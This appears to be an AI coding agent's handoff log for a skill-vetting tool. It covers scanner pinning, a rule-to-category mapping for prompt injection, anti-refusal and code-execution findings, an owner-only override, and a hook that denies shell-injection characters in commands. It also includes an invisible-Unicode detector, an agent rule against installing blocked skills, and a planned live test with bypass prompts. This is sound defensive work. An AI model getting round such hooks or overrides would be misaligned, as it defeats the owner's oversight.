# Handoff G4: M12 (SkillSpector v2.13.9 adapter, pin, mapping)

Branch `agent/20261212-093927`, base `38c5af2`. **Not committed** (waiting for the owner's OK). Model: Opus 5.5.

## Done (steps 1 to 3 of the owner's M12 approval)

1. **Mapping** (`skill_gate/scanner_map.py`, Claude, security-critical): exact SkillSpector rule id -> our category, built from
   `RULE_ID_TO_CATEGORY` and the `rule_id=` literals at commit `9af01233e8f77a83c230829787e243e56d5c24e7` (all 104 ids).
   The report's `category` string is ignored (upstream falls back to "Security"). Unknown id -> new category `scanner_unmapped`.
   Known ids without a counterpart (EA, OH, TM, TR1, TR3, RP, SC1/4/5/7, SDI, SQP) are listed explicitly as `scanner_unmapped`
   too (owner rule: never `other`), so HIGH blocks. Nothing maps to `other`. This may turn `fixture-noisy-legit` into BLOCK with
   the real scanner; the table is not tuned to the fixtures.
2. **Policy rule** (`model.py`, `policy.py`, `policy/default.json`, Claude): `scanner_unmapped` is in `FLOOR_BLOCK_HIGH_CATEGORIES`
   (HIGH/CRITICAL -> BLOCK even if the policy file drops it); MEDIUM -> REVIEW comes from the existing MEDIUM review floor.
   `scanners.skillspector.pin` = {version 2.13.9, commit 9af0123..., repository github.com/NVIDIA/SkillSpector}, required and validated.
3. **Pin check** (`skill_gate/scanner_pin.py`, Claude; owner's item 2, done by Claude because it decides a verdict): `--version` must print
   exactly `SkillSpector v2.13.9`; the install's PEP 610 `direct_url.json` must show commit and repository (uv tool install from git:
   `vcs_info`; clone + `uv sync`: the clone's detached `.git/HEAD` and `origin` URL). Files are only read. Any mismatch or unknown
   -> `scanner.unpinned` (CRITICAL, scanner_error) and the scan does not run. A PyPI wheel has no `direct_url.json` -> refused.
   The report's `metadata.skillspector_version` must match too. Lock records `{"name", "version", "commit"}`.
4. **Parser** (`scanners.py` + `gate.py` wiring, Mistral run g4-m12a-a: exit 0, all tests passed on the first run). Review fix by
   Claude (about 10 lines, tested and mutation-checked): identify first and run exactly the identified absolute executable for the
   version probe and the scan, so the pin cannot describe one binary while another runs; no executable -> `scanner.unpinned`.
   Parser:
   reads `issues[]` (`id`, `severity`, `location.file`, `location.start_line`, `explanation`); fail closed on exit code other than
   0/1, `execution_successful` not true, analysis not complete, `llm_requested` not false, any suppressed finding, bad issue.
5. `tool/executor.sh`: `scanner_map.py` and `scanner_pin.py` added to the executor's forbidden list. CLAUDE.md still lists the old
   set (not edited: owner's file).

## Tests

- New: `tests/test_scanner_map.py`, `tests/test_scanner_pin.py`; rewritten: `tests/test_scanners.py` (reports are SYNTHETIC, built from
  `nodes/report.py::_format_json` and `models.py::Finding.to_dict` at the pin); `tests/helpers.py` FakeScanner emits that shape.
- Mutation checks: 37 of 38 caught. The one not caught (`scanner_pin` size check removed) is equivalent: the read itself is capped at
  64 KiB + 1, and a truncated file never parses, so the identity stays unknown.
- `tests/test_integration_skillspector.py` (3 tests, skipped without `SKILL_GATE_REAL_SCANNER=1`) still uses the old call signature;
  it is rewritten in step 4, against real captures, after the owner confirms the install.

## Not verified

- Everything about the real scanner: `--version` output through a pipe, the real `direct_url.json` of a `uv sync` editable install,
  whether a static scan of the fixtures reports `is_complete: true` (if not, every check BLOCKs; the rule is not relaxed without the
  owner), whether static mode contacts osv.dev, the real `issues[]` content.
- The pin check cannot see edits in a clone's working tree, and trusts the venv's metadata files.
- DESIGN section 4 still says "do not rely on the exit code"; the adapter now accepts only 0 and 1 (2 = scanner error). Needs the
  owner's OK to update DESIGN.

## M12b: real scanner (owner's install confirmed 2026-12-12)

- Pin check against the real install passes without changes: editable `direct_url.json` -> `file:///home/<owner>/tools/skillspector`,
  clone `.git/HEAD` = `9af01233e8f77a83c230829787e243e56d5c24e7`, origin NVIDIA/SkillSpector; `--version` -> `SkillSpector v2.13.9`.
- Captures: `tests/fixtures/skillspector-v2.13.9/` (7 reports, scan path replaced by `/q`, exit codes, README with provenance).
  Run through skill-gate's own runner (identified absolute executable, `--no-llm`, minimal env), cwd outside the clone.

| Fixture | DESIGN 9 | Real verdict | is_complete | Scanner exit | SkillSpector issues (-> our category) |
|---|---|---|---|---|---|
| clean | PASS | PASS | true | 0 | none |
| injection | BLOCK | BLOCK | true | 1 | YR4 x2 (rce), P1, P2 (prompt_injection), PE3 (credential_access), all HIGH |
| script-exfil | BLOCK | BLOCK | true | 0 | PE3 HIGH, LP3 MEDIUM, E1 MEDIUM; our rules: exfiltration CRITICAL |
| frontmatter-hooks | REVIEW | REVIEW | true | 0 | none (our `rule.hooks_frontmatter` decides) |
| noisy-legit | REVIEW | REVIEW | true | 0 | LP3 MEDIUM (privilege), E1 MEDIUM (exfiltration) |
| symlink-escape | BLOCK | BLOCK | **false** | 0 | none; partial -> `scanner.error`; our `structure.symlink_escape` |
| binary-blob | BLOCK | BLOCK | **false** | 1 | AE1, SC9 HIGH (dropped: partial -> `scanner.error`); our `structure.binary` |

- OSV: `metadata.osv_lookup` is absent in all 7 reports: no dependency lookup ran (the fixtures have no manifests), so neither an
  OSV.dev call nor the offline fallback was exercised.
- Observations: (1) SkillSpector does not flag an escaping symlink by itself; the partial status of `symlink-escape` came from the
  SKILL.md text mentioning `notes.md` (with a SKILL.md that does not mention it, the scan is complete with no issues). Our structure
  check is what blocks it. (2) Partial scans hide the scanner's own findings behind `scanner.error` (binary-blob's AE1/SC9).
  The verdict stays BLOCK; showing them next to the error would help the owner read the report (open question).
- Tests: `tests/test_scanners.py` parse and fail-closed tests now run on the real reports (synthetic issues only for edge cases);
  `tests/test_gate.py` checks the DESIGN 9 verdicts end to end with the real reports; `tests/test_integration_skillspector.py`
  rewritten (3 tests, flag `SKILL_GATE_REAL_SCANNER=1`): pin against the install, live findings = captures, live report shape =
  captures. Run with the flag: 3/3 OK. Mutations re-run on real data: 21/21 caught.
- DESIGN section 4 exit-code text updated (owner's OK); CLAUDE.md: `scanner_map`, `scanner_pin` added to the protected list (owner's OK).

## Current state (2026-12-12, after M12b)

- Branch `agent/20261212-093927`. Commits so far: `0349579` G1, `cbbfdca` G2, `dc352b0` G2b, `a56bab5` G3, `a997019` G3b,
  `38c5af2` G4 prep notes, `b073a75` G4 M12, `7941e2e` G4 M12b. No push, no merge; `main` untouched.
- Tests: 287 OK, 3 skipped without the flag; with `SKILL_GATE_REAL_SCANNER=1` the 3 real-scanner tests pass (about 16 s).
- SkillSpector v2.13.9 installed by the owner from git at the pinned commit (`~/tools/skillspector`, `uv sync --frozen`, Python 3.12,
  symlink `~/.local/bin/skillspector`). Never from PyPI (OSV MAL-2026-6561).
- Executor runs in G4: 1 (g4-m12a-a, passed its tests on the first run; one Claude review fix: run only the identified executable).
- G3 scenarios: not run yet. Runnable now: 1, 6 (after `SKILL_GATE_UPDATE=1 ... install.sh`), and 2 to 5 once the public fixtures
  repo exists (docs/G4-prep.md section 2); the scanner part is no longer a blocker.

## Next tasks

a. **DESIGN: why the structural symlink check stays mandatory** (Claude, docs only, owner reviews the text).
   Record in DESIGN section 4 (step 2, structure) that SkillSpector v2.13.9 does not flag a symlink that escapes the skill folder:
   a skill whose SKILL.md does not mention the link scans complete with no issues; `fixture-symlink-escape` was only partial because
   its SKILL.md names `notes.md`. So `structure.symlink_escape` (and the tar `data` filter in `fetch_skill`) must never be made optional
   or delegated to the scanner. Evidence: `tests/fixtures/skillspector-v2.13.9/fixture-symlink-escape.json` and the M12b log above.
b. **Mistral task: scanner findings on an incomplete scan** (spec and failing tests by Claude first; `scanners.py` only).
   Today an incomplete report (`analysis_completeness.is_complete` false) returns only `scanner.error`, hiding what the scanner did
   find (binary-blob: AE1 and SC9 HIGH). Change: still return the `scanner.error` finding (CRITICAL, scanner_error, so the verdict
   stays BLOCK), and also return the parsed issues, so the owner sees them. They must not change the verdict on their own: either
   mark them informational (e.g. severity capped at LOW with the original severity in the message) or keep them in a separate
   `ScanResult` field shown in `check` output. Decide the shape in the spec; it must not let a partial scan ever yield PASS or REVIEW.
   The other fail-closed rules (execution_successful, llm_requested, suppressed, schema errors) keep returning `scanner.error` only.
   Test with the real `fixture-binary-blob.json` capture; mutation-check that the verdict stays BLOCK.
c. **Calibration on real trusted skills** (owner picks the skills; network only through `skill-gate check`, `--no-llm`).
   Run `skill-gate check` on a small set of widely used, trusted skills (for example Anthropic's own public skills) and record
   verdicts, findings and `is_complete`. Goal: measure false positives of our rules and of the mapping (especially rules mapped to
   `scanner_unmapped`, which block at HIGH) before G5. Do not change the mapping or the policy from the results without the owner;
   report each disagreement with a recommendation. Store any captured reports only if the skills' licences allow it.

## Status after tasks a, b, c (2026-12-12, not committed yet)

- (a) DESIGN 4.1 step 2: four lines on why `structure.symlink_escape` and the tar `data` filter stay mandatory (owner reviews the text).
- (b) Partial scans: `scanner.error` (CRITICAL) first, then the scanner's issues capped at LOW with
  "partial scan, not counted, scanner severity <SEV>: ..."; the error message names up to 5 `path: reason_code` pairs (max 400 chars).
  Every other fail-closed rule stays error-only; a version mismatch stays `scanner.unpinned` only. Mistral run g4-b-a: exit 0,
  all tests passed on the first run. One Claude review fix (1 line + 1 test): cap the whole message at 400 characters, since
  reason codes were not cut. Mutation checks: 11 distinct mutations, all caught after two tests were tightened (dedupe and the
  5-reason limit first survived; the 80-character path cut needed its own test). Tests: 297 OK, 3 skipped; with
  `SKILL_GATE_REAL_SCANNER=1` 3/3 OK (also under `unshare -rn`).
- Correction to M12 (section "Done", item 1): the mapping does NOT cover every id at the pin. Calibration hit `AST4`
  (behavioral_ast analyzer, "subprocess module call"), which is not in `RULE_CATEGORIES`. It fails closed (unknown id ->
  `scanner_unmapped`, HIGH blocks, MEDIUM reviews). The full AST family has not been enumerated; `scanner_map.py` is unchanged.
- (c) Calibration: `reports/G4-calibration.md`. 8 of 10 widely used skills BLOCK, none for a real red flag. Recommendations
  there wait for the owner; mapping and policy were not changed.

## G4d: owner decisions after the calibration (2026-12-12) = next tasks

Commit `713bd96` holds tasks a-c. Owner's answers: DESIGN text of (a) approved; read-only grep of the pinned clone approved (done,
facts below); raw calibration data stored in `~/tools/skill-gate-calibration/2026-12-12/` (README there; untrusted data, never
execute). Evidence for every task: `reports/G4-calibration.md`. Usual rules: spec + failing tests first; `model.py`, `policy.py`,
`claude_hook.py`, `scanner_map.py`, `scanner_pin.py` are Claude-only (security-critical); other modules go to Mistral
(`tool/executor.sh`); commit only after the owner's OK. DESIGN 4.1/4.2 must be updated for R1, R5, R6 (owner approved the decisions;
show him the text).

### Facts from the read-only grep (`~/tools/skillspector` at `9af01233e8f77a83c230829787e243e56d5c24e7`, clean tree)

All quoted ids in `src/skillspector/**/*.py` compared with `RULE_CATEGORIES`. Missing **issue** ids: `AST1`..`AST10`
(`nodes/analyzers/behavioral_ast.py`, `_RULE_SEVERITIES`) and `AE7` (`nodes/finalize_inspection_ledger.py:1130`, HIGH,
"File exceeds the analyzable size limit; trailing content was not inspected"). The other hits are not issue ids: `SSR-1`
(structured_summaries entry), `ASI02`/`ASI16` (framework tags), `PS0`-`PS4` (shell variable names), `T3` (confusables table), `UTF-8`.
Every id in our table exists in the source.

| id | Pattern (scanner default severity) | Proposed category |
|---|---|---|
| AST1 | exec() (HIGH) | remote_code_execution |
| AST2 | eval() (HIGH) | remote_code_execution |
| AST3 | `__import__()` dynamic import (MEDIUM) | remote_code_execution |
| AST4 | subprocess call (MEDIUM) | privilege (local command, same reasoning as TM in R3) |
| AST5 | os.system / exec family (HIGH) | remote_code_execution |
| AST6 | compile() (MEDIUM) | obfuscation |
| AST7 | dynamic getattr (LOW) | obfuscation |
| AST8 | exec/eval fed by network or decoded data (CRITICAL) | remote_code_execution |
| AST9 | reflective getattr to an exec sink (HIGH) | obfuscation |
| AST10 | insecure deserialization (MEDIUM) | remote_code_execution (like DS1-4) |
| AE7 | file partially inspected, size limit (HIGH) | obfuscation (like AE1-6) |

Note: AST5 HIGH -> BLOCK will hit skills whose scripts call `os.system`; that is the floor working, R5 is the way out.

### Tasks, in this order

1. **Mapping (Claude, `scanner_map.py`, `model.py`)**: add AST1-10 and AE7 as above. R3: TM1-4 -> `privilege`. R4: AR1-3 -> new
   category `anti_refusal`; OH1-3 -> new category `output_handling` (both REVIEW-only: not in any block list, HIGH reviews through
   the MEDIUM threshold). P1-P5 stay `prompt_injection` (BLOCK at HIGH). Update `tests/test_scanner_map.py`, module docstring,
   and `REAL_EXPECTED` if a capture changes category. No floor in `policy.py` changes; `default.json` unchanged.
2. **R1 partial scans (Claude spec, `scanners.py` by Mistral; `model.py` category by Claude)**: if `is_complete is False` and the
   ledger has at least one reason and every `reason_code` is in {`static_parse_limit`, `reference_missing`}: return one finding
   `scanner.partial` (MEDIUM, new category `scanner_partial`, message = the existing reason list) plus the scanner's issues at full
   severity (no cap). Any other reason code, an unknown code, or no usable reason -> today's behaviour (`scanner.error` + capped LOW).
   `scanner_partial` must not be in `FLOOR_BLOCK_CATEGORIES`; MEDIUM -> REVIEW by the threshold floor. Test with the real
   binary-blob capture (stays BLOCK) and synthetic partial reports; mutation-check both branches.
3. **R6 (`structure.py`, Mistral)**: frontmatter `name` valid but different from the folder -> `structure.name_mismatch` MEDIUM
   (REVIEW), message says the skill will be installed under the folder name `--skill`. Invalid or missing `name` stays BLOCK.
   Check that `structure` is not a floor category for this finding (`policy.py` floors are `scanner_error`, `source`; `structure`
   CRITICAL findings still block through severity).
4. **R2 (`source.py`, `cli.py`, `gate.py`, Mistral)**:
   - member limit: count only members under the selected skill folder (keep 2000 there); separate whole-archive cap 50000 members
     (constant in `source.py`); the 50 MB download cap stays. Over the whole-archive cap -> `SourceError` "repository archive has N
     entries, more than skill-gate reads (50000); pick a smaller source" (exit 30, not a verdict).
   - `--path <repo-relative folder>` on `check` and `install`: select exactly `<top>/<path>/SKILL.md`; the last path part must equal
     `--skill`; reject `..`, absolute paths, empty parts. Without `--path` and with several matches: `SourceError` listing the
     candidate paths (max 10) and the hint to use `--path`. Store the path in the lock (`skill_path` already exists).
     The hook needs no change (`--path` keeps the command plain); add a hook test that proves it.
5. **R5 owner override (policy part by Claude, CLI/gate/ledger wiring by Mistral)**:
   - `skill-gate install <src> --skill <n> --scope <s> --token <t> --override "<reason>"` installs a BLOCK only if EVERY blocking
     finding has `source == "skillspector"` and a rule `skillspector.<id>` (a scanner issue). Anything else blocking makes the
     override impossible: `structure.*` (symlink escape, binary, name), `source.*`, `rule.*` (incl. hooks that fetch from the
     network), `scanner.error`, `scanner.unpinned`. The function deciding "overridable" lives in `policy.py` (Claude) and returns
     the list of non-overridable reasons.
   - reason: required, 10-300 printable characters, stripped; it is recorded verbatim in the ledger line (`note=override: ...`) and in
     the lock entry (`"override": {"reason", "user", "at", "rules": [...]}`), verdict stays `BLOCK` in the lock.
   - binding: the token already binds name, SHA and tree hash; the override is given per install and never stored for reuse, so a
     different SHA needs a new check and a new override. Test it (install with an old token after the SHA moved is refused).
   - host: install stays behind `permissions.ask`; the hook already treats `skill-gate install ... --override "text"` as canonical
     (`ask`) when the reason has no `$`, backticks or shell operators; a reason with them is denied (fail closed). Add hook tests.
   - Open question for the owner before coding: may CRITICAL scanner findings (e.g. YR1-4 malware signatures, AST8) be overridden?
     Recommended default: no (only HIGH and below).
6. **Usability (`gate.py`, `cli.py`, Mistral)**:
   - collapse findings with the same (rule, file, severity, category, source) into one, keeping the first line, message suffixed
     " (+N more in this file)"; collapse before `evaluate`, so verdicts do not change (test that).
   - stderr summary: per category the count and the most severe finding, categories most severe first, all categories (not 3).
   - BLOCK: no token unless overridable; if overridable print the exact `--override "<reason>"` hint; if not, print the
     non-overridable reasons.
7. **Re-run the calibration offline** (no new fetches): `~/tools/skill-gate-calibration/2026-12-12/scripts/check.py` with the archives
   in `dl/`, a NEW `XDG_CACHE_HOME`, under `unshare -rn`; the same 10 skills plus caveman with `--path skills/caveman` (and
   `plugins/caveman/skills/caveman` for comparison). Store outputs under `~/tools/skill-gate-calibration/<date>-g4d/`, add a
   "Re-run after G4d" section to `reports/G4-calibration.md`. Target: most trusted skills PASS or REVIEW without override;
   every remaining BLOCK explained (rule, file, line) and overridable. A BLOCK that is not overridable on a trusted skill goes to
   the owner, never into a rule change.

## Status after G4d (2026-12-12, not committed; waiting for the owner's OK)

Done, in the order of the task list (Claude = written by Claude, security-critical; M = Mistral via `tool/executor.sh`):

1. Mapping (Claude, `scanner_map.py`, `model.py`): AST1-10 and AE7 added as in the table above (re-checked read-only against
   `behavioral_ast.py::_RULE_SEVERITIES` and `finalize_inspection_ledger.py:1130` at the pin); TM1-4 and AST4 -> `privilege`;
   AR1-3 -> new `anti_refusal`; OH1-3 -> new `output_handling` (both in no block list). New category `scanner_partial`.
   No floor and no `default.json` change.
2. R1 (`scanners.py`, M run g4d-r1-a, no fix): `PARTIAL_ALLOWED_REASONS`; decided on the RAW ledger (list, >= 1 entry, every
   entry a dict with an allowlisted `reason_code`, `outcome == "partial"`, `fatal is False`, non-empty `path`). Allowed ->
   `scanner.partial` MEDIUM + issues at full severity; anything else -> unchanged error branch. Real captures unchanged.
3. R6 (`structure.py`, M run g4d-r6-a + Claude review fix): `structure.folder_mismatch` CRITICAL (`--skill` != folder),
   `structure.invalid_name` CRITICAL (missing/invalid), `structure.name_mismatch` MEDIUM (valid, differs). Review fix
   (8 lines, covered by tests/test_structure.py): the executor wrote `try/except/elif`, a syntax error; replaced by `_valid_name()`.
4. R2 (`source.py`, `gate.py`, `cli.py`; M runs g4d-r2a-a and g4d-r2b-a, no fix): skill folder cap 2000, whole archive 50000
   (`SourceError`, exit 30); `--path` on check/install (`validate_repo_path`, validated before any download), ambiguity lists
   up to 10 candidates; `skill_path` in the lock. Hook needs no change for `--path` (tests added).
5. R5 override: `policy.py` (Claude): `Verdict.blocking`, `override_blockers`, `validate_override_reason`,
   `OVERRIDE_MAX_SEVERITY = "HIGH"` (owner answer: CRITICAL never). `claude_hook.py` (Claude): the claim above that the hook
   already denied shell characters in the reason was FALSE (shlex keeps `;`, `|`, `$VAR` inside a quoted token; 26 new tests
   failed first). Now: exactly one `--override <v>` / `--override=<v>`, no `$` `` ` `` `\` `;` `&` `|` `<` `>` `(` `)`, no
   control characters, no argparse abbreviation (`--overr`), else deny; allowed -> `ask` with an override-specific message.
   Wiring `gate.py`/`cli.py` (M run g4d-r5-a, no fix): reason validated before `check` runs; lock `override` record; ledger
   `note=override: ...`; `install` parser `allow_abbrev=False`.
6. Usability (`gate.py`, `cli.py`, M run g4d-6-a, no fix): `collapse_findings` before `evaluate`; stderr summary of all
   categories with counts; BLOCK prints a token and the exact `--override "<reason>"` command only when overridable, else the
   reasons (max 5) and no token (JSON `token: null`, new keys `overridable`, `override_blockers`).
7. Calibration re-run offline: `reports/G4-calibration.md`, section "Re-run after G4d". BLOCK 8 -> 4 (3 overridable, 1 not:
   writing-skills, `obfuscated_instruction_text`).

DESIGN 4 (command table), 4.1 steps 2 and 4, 4.2 (BLOCK line, owner override), 4.3 (lock fields) updated: owner reviews the text.

Tests: 377 OK, 3 skipped (was 297); with `SKILL_GATE_REAL_SCANNER=1` under `unshare -rn` 3/3 OK.
Mutation checks: 97 mutations over mapping, R1, R6, R2a/b, override policy, hook, wiring and output; 97 caught (after one
added test each for: tar member repeated at `--path`, `--override` right after `install`). The first runs used a harness that
could reuse a stale `.pyc` (same size, same second); all 97 were re-run with bytecode writing off and the cache cleared.
Executor runs in G4d: 6, all exit 0; 5 passed review without a code fix, 1 needed a Claude fix (R6 syntax error).

Open for the owner (each with a recommended default):
- AE1 HIGH restates an allowlisted partial scan and is the only blocker of react-best-practices. Default: keep (override works).
- writing-skills: `obfuscated_instruction_text` cause unverified. Default: stays BLOCK, no rule change.
- Judgment layer text: SKILL.md says "`BLOCK` is never installable", now only true for the agent. Proposed wording (owner
  approves): "`BLOCK`: never install, never suggest `--override`; only the owner may decide that, from the `check` output."
  and mention `--path` in workflow.md's check step. Not edited.
- `--override` does not require `--accept-review` for REVIEW findings next to the BLOCK. Default: keep (the override is the
  stronger statement; the owner sees all groups in the check output).

Not verified after G4d:
- R6: which name Claude Code uses when frontmatter `name` differs from the folder (not checked in the docs); if it is the
  frontmatter name, a REVIEW-level mismatch can still shadow another installed skill.
- R5: no real `install --override` has run, and the real Claude Code permission prompt for it was not seen (unit tests and
  FakeScanner only).
- Hiding the token for a non-overridable BLOCK is cosmetic (it can be computed from name, SHA and tree hash in the JSON);
  the control is `override_blockers` inside `install`.
- Older than G4d: the hook still asks (does not deny) for a bare `$VAR` in other arguments of a sensitive command
  (`--path`, `--token`). Proposed default: deny `$` anywhere in a sensitive skill-gate command. Not coded.
- DESIGN: the command table (section 4) and 4.3 lock fields were also edited (not pre-approved: keep or revert).

## G4d closed (2026-12-12): owner answers

Commit `ae299bb` "Calibrate policy and add owner override (G4d)". Owner answers to the G4d questions:
1. AE1 HIGH on an allowlisted partial scan: keep (override covers it).
2. writing-skills: becomes task E2 below.
3. SKILL.md wording approved as proposed; add `--path` to workflow.md (task E4).
4. `--override` without `--accept-review`: keep.
5. All DESIGN.md changes kept, including the command table and the 4.3 lock fields.
6. Deny `$` anywhere in a sensitive skill-gate command: approved (task E1).

## G4e: next tasks (owner, 2026-12-12), in this order

Usual rules: spec and failing tests first; `claude_hook.py`, `policy.py`, `model.py`, `scanner_map.py`, `scanner_pin.py`
Claude-only; other modules through `tool/executor.sh`; mutation-check every decision; commit only after the owner's OK.

**E1. Hook: deny `$` anywhere in a sensitive command** (Claude, `claude_hook.py`, security-critical).
- A canonical `skill-gate install|uninstall|enable ...` whose raw command text contains `$` anywhere (any argument, any
  quoting: `--token $T`, `--path "$P"`, `'$x'`) -> deny. Today only `$(`/backtick (anywhere) and `$` inside the
  `--override` value are denied; a bare `$VAR` in other arguments still gets `ask`.
- Tests: each argument position, single/double quotes, `${X}`, `$1`; read-only `skill-gate check ... $X` is out of scope
  (not sensitive) and keeps today's behaviour. Mutation-check.

**E2. Own deterministic Unicode check for `obfuscated_instruction_text`** (spec + tests by Claude; the code-point predicate
is security-critical: Claude writes it; wiring in `scanners.py`/`gate.py` by Mistral).
- Today a partial scan with reason `obfuscated_instruction_text` is `scanner.error` (BLOCK, not overridable).
- New: when the incomplete-scan reasons are cleared as below and skill-gate's own check finds, in EVERY file the ledger flags
  with `obfuscated_instruction_text`, no zero-width characters, no bidi controls, no Unicode tag characters (U+E0000 block)
  and no private-use characters, treat it like the R1 cases: `scanner.partial` (MEDIUM, REVIEW) and the scanner's issues
  counted at full severity. Otherwise BLOCK as today.
- **Interpretation to confirm with the owner before coding**: the owner wrote "the only incomplete-scan reason is
  obfuscated_instruction_text". writing-skills has three reasons (`reference_missing`, `obfuscated_instruction_text`,
  `static_parse_limit`), so the literal reading would leave it BLOCK and the re-run would show nothing. Recommended reading:
  every ledger entry is either an R1-allowlisted entry or an `obfuscated_instruction_text` entry, each entry still
  `outcome == "partial"`, `fatal is False`, non-empty `path`.
- Character classes (proposal, Claude reviews): zero-width U+200B-U+200D, U+2060-U+2064, U+FEFF (anywhere except offset 0
  of the file), U+180E; bidi U+061C, U+200E, U+200F, U+202A-U+202E, U+2066-U+2069; tags U+E0000-U+E007F; private use
  U+E000-U+F8FF, U+F0000-U+FFFFD, U+100000-U+10FFFD.
- Fail closed: a flagged path that is absolute, contains `..`, is not a regular file inside the quarantined skill folder
  (no symlink), is not valid UTF-8, or is larger than `max_file_bytes` -> BLOCK as today. The check reads files as data only.
- The `scanner.partial` message says the Unicode check cleared the file(s). Tests: synthetic ledgers plus a fixture file
  with each forbidden class (inert, written by the test; no real secrets); real binary-blob and symlink-escape captures stay
  unchanged. Re-run the offline calibration for writing-skills (same archives, fresh `XDG_CACHE_HOME`, `unshare -rn`) and
  add the result to `reports/G4-calibration.md`.

**E3. Name collision guard on install** (spec + tests by Claude, `gate.py` by Mistral).
- `install` refuses (InstallRefused, exit 20) when the new skill's frontmatter `name` or its folder name (`--skill`) equals
  the name of another installed skill, unless the install replaces the same lock entry (same name, same scope; the existing
  backup logic applies). Covers the R6 risk: a frontmatter name that differs from the folder can shadow another skill if
  the host uses the frontmatter name (unverified).
- "Installed" = lock entries of both scopes (their folder name and their frontmatter name) and every folder in the skill
  roots of both scopes (`.claude/skills`, `.agents/skills`; tracked, untracked and host-managed), with the frontmatter
  `name` of each folder's SKILL.md read as data (unreadable or missing -> folder name only).
- Record the frontmatter name in the lock entry (new field, e.g. `skill_name`) so later checks need no file reads.
- Applies to `--override` installs too. Tests: collision by folder, by frontmatter, across scopes, replace-same-entry
  allowed, untracked folder collision, message names both skills and paths.

**E4. Judgment-layer wording** (Claude, docs; text approved by the owner).
- SKILL.md line "`BLOCK` is never installable. ..." -> "`BLOCK`: never install, never suggest `--override`; only the owner
  may decide that, from the `check` output." (rest of the line unchanged).
- workflow.md: the `check` step and example show `[--path <folder>]` and when to use it (the error lists the candidates).
- Keep the size targets (`tests/test_skill_text.py`: SKILL.md <= 3.5 kB, workflow.md <= 6 kB) and update its required-rule
  checks if they quote the old line.

**E5. Live gap-mode test, prepared for the owner** (Claude prepares, the owner runs it; nothing runs from Claude's side).
- A throwaway project under `/tmp` with skill-gate enabled (`skill-gate enable claude-code --project <dir>`) and the
  skilleto-guard skill available to the session, plus one realistic task where an existing public skill would help
  (pick one from the calibration set whose `check` is PASS or REVIEW, e.g. caveman `--path skills/caveman` or grill-me).
- Decide first how the skilleto-guard skill gets into the project without a SessionStart audit warning (install.sh to user
  scope, or note that a manual copy will be reported as untracked and why).
- Deliverable: `docs/G4e-live-test.md` with exact steps, one command per block, the expected decisions written down before
  the run (DESIGN 10: expected decisions first), cleanup commands, and what to send back (ledger line, lock entry, check output).

Then stop at the G4e checkpoint.

## Status after G4e (2026-12-12, not committed; waiting for the owner's OK)

Owner answers during G4e: E2 reading = "every ledger entry is R1-allowlisted or `obfuscated_instruction_text`"; read-only
grep of the pinned clone approved; E2 direction changed after the grep (see below); E3 covers untracked and host-managed
folders and records `skill_name`; untracked folder AT the install target = replacement with backup (not a collision); new
command `skill-gate adopt <path>` (in place, token for REVIEW/BLOCK).

Done (Claude = security-critical, written by Claude; M = Mistral via `tool/executor.sh`):

- **E1** (Claude, `claude_hook.py`): any `$` in a canonical sensitive command -> deny (all arguments, all quoting).
  `adopt` is sensitive (SENSITIVE + word regex); the override message says "accepts" instead of "installs".
- **E2**: grep result (pinned 9af0123): `obfuscated_instruction_text` comes from the declared-marker reconstruction
  (`security_reconstruction.build_declared_marker_views`, phase `static`) or from inter-character separators
  (`artifact_integrity`, phase `artifact_interpretation`, with AE6 HIGH). Not about invisible characters, so the owner chose:
  cleared files -> `scanner.obfuscated_text` HIGH (`obfuscation`, source skillspector) = overridable BLOCK, never REVIEW.
  - `skill_gate/unicode_check.py` (Claude, new, added to the executor's deny list in `tool/executor.sh`): owner's classes
    plus review additions: every `Cf`/`Co`/`Cs`, `Cc` except TAB/LF/CR, U+2028/2029, U+034F, Hangul fillers, U+2800,
    VS1-14 and the VS supplement always, U+FE0E/FE0F only once right after a visible character, noncharacters; BOM only at
    offset 0. Path: plain relative, lstat on every component, no symlink, regular file, O_NOFOLLOW|O_NONBLOCK, same inode,
    size cap before and after reading, strict UTF-8.
  - `policy.py` (Claude): `OBFUSCATED_TEXT_RULE`; `_overridable` accepts exactly that rule, HIGH, obfuscation, skillspector.
  - `scanners.py` + `gate.py` wiring (M run g4e-e2-a + Claude review fix, 2 lines: only `None` clears a file; `""`/`True`
    were treated as clean, a fail-open my spec allowed; covered by `test_anything_but_none_from_the_check_is_a_problem`).
  - Calibration re-run offline: writing-skills now BLOCK, overridable (as predicted); the other 11 unchanged.
- **E3** (M run g4e-e3-a, no fix): `_name_collision` (lock entries of both scopes + every child of both skill roots of both
  scopes, SKILL.md read as data with O_NOFOLLOW|O_NONBLOCK, 64 KiB cap; case-insensitive; target excluded); `skill_name` in
  CheckResult, check JSON and lock entry.
- **adopt**: `gate.adopt` + `_check_folder` refactor + `make_adopt_token` (domain `skill-gate-adopt-v1`) + `AdoptRefused`
  (M run g4e-a1-a, no fix); CLI `adopt` (allow_abbrev=False, exit 0/20/30, prints the exact next command) and
  `Bash(skill-gate adopt *)` in `permissions.ask` (M run g4e-a2-a, no fix). Only `<project>/.claude/skills/<name>` or
  `~/.claude/skills/<name>`; host-managed, symlinks, already-locked names, `|` in the path refused; tree hash before the
  copy, of the copy, and after the check must match; lock/ledger `local:<path>@<tree hash>`.
- **E4** (Claude): SKILL.md BLOCK line as approved; workflow.md `[--path <folder>]` in check/install and when to use it.
  Sizes: SKILL.md 2664 B, workflow.md 5176 B.
- **E5**: `docs/G4e-live-test.md`. Expected adopt result grounded by one offline run (temp HOME, `unshare -rn`): REVIEW,
  EA2 + RP1 MEDIUM in SKILL.md:15-16; second run with token registers it; audit clean.
  User scope checked read-only (only host-managed `synced`, empty user lock): no collision expected. Step 11 adds
  deterministic hook probes from the terminal, because Claude may refuse the bypass prompts on its own.
- Docs: `docs/G2-enforcement.md` hook rule 1 and ask rules updated (adopt, `$`).

Tests: 472 OK, 3 skipped (was 377); `SKILL_GATE_REAL_SCANNER=1` under `unshare -rn` 3/3 OK.
Mutation checks (copy of the repo, `-B`, no bytecode): 80 distinct mutations applied over hook, predicate, policy,
scanners wiring, E3, adopt, CLI and settings (one more, `gate-limit`, did not apply in batch 1 after the adopt refactor
renamed a variable; the harness did not print that; it was rewritten and applied in batch 2, and the harness now prints
bad mutations). 74 caught; 6 of them only after a new test: read cap, backslash in the path, first problem reported,
folder-name case (E3), symlinked `.claude` (adopt), copy differs from the folder (adopt). 6 equivalent (redundant layers):
Cf covers the zero-width list; an empty path part covers an absolute path; fstat covers the S_ISREG check (2 mutations);
the root match and the `folder == target` check back each other (2 mutations).
Executor runs in G4e: 4, all exit 0; 3 passed review without a code fix, 1 needed a 2-line Claude fix (E2 fail-open).

